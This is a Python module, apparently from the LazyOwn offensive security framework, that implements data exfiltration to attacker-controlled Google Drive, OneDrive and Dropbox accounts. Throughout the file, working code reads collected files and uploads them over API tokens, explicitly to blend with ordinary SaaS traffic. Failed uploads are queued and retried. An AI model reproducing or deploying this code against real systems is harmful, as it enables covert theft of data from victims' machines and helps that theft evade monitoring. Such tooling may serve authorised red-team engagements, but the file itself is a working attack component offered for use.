"""Cloud exfiltration profiles — Drive, OneDrive and Dropbox uploads.

LazyOwn per-session exfiltration profiles that ship collected data
to operator-controlled cloud storage over API tokens, blending with ordinary
SaaS traffic. Files that cannot be uploaded (missing token, offline) queue in
``sessions/exfil_queue/`` and retry on ``flush_queue``. The module never
raises: every failure is recorded to ``sessions/exfil_log.jsonl``.

Contract:
    - CloudExfilConfig: provider endpoints and token bundle.
    - CloudExfilManager: route/queue/flush uploads; injected I/O, testable.

Tokens are read from the payload ``cloud_exfil`` section (never hardcoded):
    "cloud_exfil": {
        "enabled": true,
        "provider": "dropbox",
        "tokens": {"gdrive": "...", "onedrive": "...", "dropbox": "..."},
        "queue_dir": "sessions/exfil_queue"
    }
"""

from __future__ import annotations

import json
import logging
import shutil
import time
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

PROVIDERS = ("gdrive", "onedrive", "dropbox")
DEFAULT_QUEUE_DIR = "sessions/exfil_queue"
DEFAULT_LOG_PATH = "sessions/exfil_log.jsonl"
UPLOAD_TIMEOUT_S = 60
QUEUE_RETRY_LIMIT = 3

GDRIVE_UPLOAD_URL = "https://www.googleapis.com/upload/drive/v3/files"
ONEDRIVE_UPLOAD_URL = "https://graph.microsoft.com/v1.0/me/drive/root:"
DROPBOX_UPLOAD_URL = "https://content.dropboxapi.com/2/files/upload"

log = logging.getLogger("cloud_exfil")


@dataclass
class CloudExfilConfig:
    """Configuration bundle for cloud exfiltration.

    Attributes:
        enabled: Whether cloud exfiltration is active.
        provider: Active provider name (gdrive, onedrive, dropbox).
        tokens: Provider access tokens keyed by provider name.
        queue_dir: Directory staging files that fail to upload.
        timeout_s: Per-upload HTTP timeout in seconds.
        extra_headers: Optional headers merged into every request.
    """

    enabled: bool = False
    provider: str = "dropbox"
    tokens: dict[str, str] = field(default_factory=dict)
    queue_dir: str = DEFAULT_QUEUE_DIR
    timeout_s: int = UPLOAD_TIMEOUT_S
    extra_headers: dict[str, str] = field(default_factory=dict)

    @staticmethod
    def from_dict(raw: dict[str, Any]) -> CloudExfilConfig:
        """Build a CloudExfilConfig from a payload configuration dict."""
        provider = str(raw.get("provider", "dropbox")).strip().lower()
        if provider not in PROVIDERS:
            provider = "dropbox"
        tokens_raw = raw.get("tokens", {}) or {}
        tokens = {str(k).lower(): str(v) for k, v in tokens_raw.items() if str(v)}
        return CloudExfilConfig(
            enabled=bool(raw.get("enabled", False)),
            provider=provider,
            tokens=tokens,
            queue_dir=str(raw.get("queue_dir", DEFAULT_QUEUE_DIR)),
            timeout_s=int(raw.get("timeout_s", UPLOAD_TIMEOUT_S)),
            extra_headers={str(k): str(v) for k, v in (raw.get("extra_headers", {}) or {}).items()},
        )

    @staticmethod
    def from_payload(payload: dict[str, Any]) -> CloudExfilConfig:
        """Build a CloudExfilConfig from the LazyOwn payload dict."""
        section = payload.get("cloud_exfil", {}) or {}
        return CloudExfilConfig.from_dict(section)


class CloudExfilManager:
    """Cloud exfiltration router with offline queueing.

    Args:
        config: CloudExfilConfig instance.
        log_path: JSONL audit log path for upload outcomes.
    """

    def __init__(self, config: CloudExfilConfig, log_path: str = DEFAULT_LOG_PATH) -> None:
        self.config = config
        self.log_path = log_path

    def upload(self, file_path: str, session_id: str = "") -> dict[str, Any]:
        """Upload one file to the configured provider.

        Args:
            file_path: Local file to upload.
            session_id: Optional session marker recorded in the audit log.

        Returns:
            Outcome dict with ``status`` (uploaded|queued|error),
            ``provider`` and ``detail``.
        """
        outcome: dict[str, Any] = {"file": file_path, "provider": self.config.provider, "session": session_id}
        if not self.config.enabled:
            outcome["status"] = "error"
            outcome["detail"] = "cloud_exfil disabled in payload"
            return self._record(outcome)
        source = Path(file_path)
        if not source.is_file():
            outcome["status"] = "error"
            outcome["detail"] = f"file not found: {file_path}"
            return self._record(outcome)
        token = self.config.tokens.get(self.config.provider, "")
        if not token:
            queued = self._queue(file_path)
            outcome["status"] = "queued"
            outcome["detail"] = f"no token for provider '{self.config.provider}', staged at {queued}"
            return self._record(outcome)
        try:
            uploaded = self._dispatch(source, token)
            outcome["status"] = "uploaded" if uploaded else "error"
            outcome["detail"] = "upload ok" if uploaded else "upload rejected by provider"
        except Exception as exc:
            queued = self._queue(file_path)
            outcome["status"] = "queued"
            outcome["detail"] = f"upload failed ({exc}); staged at {queued}"
        return self._record(outcome)

    def flush_queue(self) -> dict[str, Any]:
        """Retry every queued file against the configured provider.

        Each staged file carries an attempt counter in its name
        (``<ts>_<n>_<name>``). A failed flush increments the counter;
        past ``QUEUE_RETRY_LIMIT`` the file is dropped (the audit log
        already carries the outcome) so the queue never duplicates or
        grows unboundedly. Direct ``_dispatch`` on the staged copy: the
        re-queue path is bypassed, so a retry never enqueues a new copy.

        Returns:
            Summary dict with ``retried``, ``uploaded``, ``kept``, ``dropped`` counts.
        """
        summary = {"retried": 0, "uploaded": 0, "kept": 0, "dropped": 0}
        queue_dir = Path(self.config.queue_dir)
        if not queue_dir.is_dir():
            return summary
        token = self.config.tokens.get(self.config.provider, "")
        for staged in sorted(queue_dir.iterdir()):
            if not staged.is_file():
                continue
            summary["retried"] += 1
            try:
                uploaded = bool(token) and self._dispatch(staged, token)
            except Exception as exc:
                log.debug(f"queue retry failed for {staged}: {exc}")
                uploaded = False
            if uploaded:
                summary["uploaded"] += 1
                try:
                    staged.unlink()
                except OSError as exc:
                    log.debug(f"queue cleanup failed for {staged}: {exc}")
                continue
            attempts = _staged_attempts(staged.name)
            if attempts + 1 >= QUEUE_RETRY_LIMIT:
                summary["dropped"] += 1
                try:
                    staged.unlink()
                except OSError as exc:
                    log.debug(f"queue drop failed for {staged}: {exc}")
                    summary["dropped"] -= 1
                    summary["kept"] += 1
                continue
            summary["kept"] += 1
            self._bump_attempts(staged, attempts)
        return summary

    def _bump_attempts(self, staged: Path, attempts: int) -> None:
        """Rewrite the staged filename with an incremented attempt counter.

        Args:
            staged: Current staged file path.
            attempts: Current attempt count embedded in the name.
        """
        parts = staged.name.split("_", 2)
        if len(parts) < 3:
            return
        new_name = f"{parts[0]}_{attempts + 1}_{parts[2]}"
        try:
            staged.rename(staged.parent / new_name)
        except OSError as exc:
            log.debug(f"attempt bump failed for {staged}: {exc}")

    def _dispatch(self, source: Path, token: str) -> bool:
        """Perform the provider upload and return True on success.

        Args:
            source: Local file to upload.
            token: Provider bearer token.

        Returns:
            True when the provider accepted the upload.

        Raises:
            Exception: Propagates transport errors to the caller.
        """
        import requests

        data = source.read_bytes()
        name = source.name
        headers = {"Authorization": f"Bearer {token}", **self.config.extra_headers}
        if self.config.provider == "dropbox":
            headers["Dropbox-API-Arg"] = json.dumps({"path": f"/{name}", "mode": "add"})
            headers["Content-Type"] = "application/octet-stream"
            response = requests.post(DROPBOX_UPLOAD_URL, headers=headers, data=data, timeout=self.config.timeout_s)
        elif self.config.provider == "gdrive":
            headers["Content-Type"] = "application/octet-stream"
            response = requests.post(
                GDRIVE_UPLOAD_URL,
                params={"uploadType": "media", "name": name},
                headers=headers,
                data=data,
                timeout=self.config.timeout_s,
            )
        else:
            headers["Content-Type"] = "application/octet-stream"
            from urllib.parse import quote

            url = f"{ONEDRIVE_UPLOAD_URL}:/{quote(name)}:/content"
            response = requests.put(url, headers=headers, data=data, timeout=self.config.timeout_s)
        return 200 <= response.status_code < 300

    def _queue(self, file_path: str) -> str:
        """Stage a failed upload for later retry.

        Args:
            file_path: Local file to stage.

        Returns:
            The staged path, empty string on staging failure.
        """
        try:
            queue_dir = Path(self.config.queue_dir)
            queue_dir.mkdir(parents=True, exist_ok=True)
            staged = queue_dir / f"{int(time.time())}_0_{Path(file_path).name}"
            shutil.copy2(file_path, staged)
            return str(staged)
        except Exception as exc:
            log.debug(f"queue staging failed for {file_path}: {exc}")
            return ""

    def _record(self, outcome: dict[str, Any]) -> dict[str, Any]:
        """Append one outcome to the JSONL audit log and return it.

        Args:
            outcome: Outcome dict to record.

        Returns:
            The same outcome dict enriched with a timestamp.
        """
        outcome["timestamp"] = datetime.now(UTC).isoformat()
        try:
            log_file = Path(self.log_path)
            log_file.parent.mkdir(parents=True, exist_ok=True)
            with open(log_file, "a", encoding="utf-8") as handle:
                handle.write(json.dumps(outcome) + "\n")
        except Exception as exc:
            log.debug(f"exfil log append failed: {exc}")
        return outcome


def _staged_attempts(name: str) -> int:
    """Return the attempt counter embedded in a staged filename.

    Args:
        name: Staged filename (``<ts>_<n>_<name>``).

    Returns:
        The attempt count; 0 when the name has no counter.
    """
    parts = name.split("_", 2)
    if len(parts) < 3:
        return 0
    try:
        return int(parts[1])
    except ValueError:
        return 0


__all__ = [
    "DROPBOX_UPLOAD_URL",
    "GDRIVE_UPLOAD_URL",
    "ONEDRIVE_UPLOAD_URL",
    "PROVIDERS",
    "CloudExfilConfig",
    "CloudExfilManager",
]
